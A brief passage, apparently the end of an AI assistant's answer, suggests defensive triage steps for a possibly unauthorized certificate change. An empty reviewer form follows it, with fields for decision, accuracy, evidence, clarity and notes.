Test, for triage: preserve the certificate file and the deployment records, check the fingerprint with the network team through a channel independent of the change, and trace the commit. If the change is unauthorized, roll it back through configuration management so it isn't reinstalled, and investigate.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---
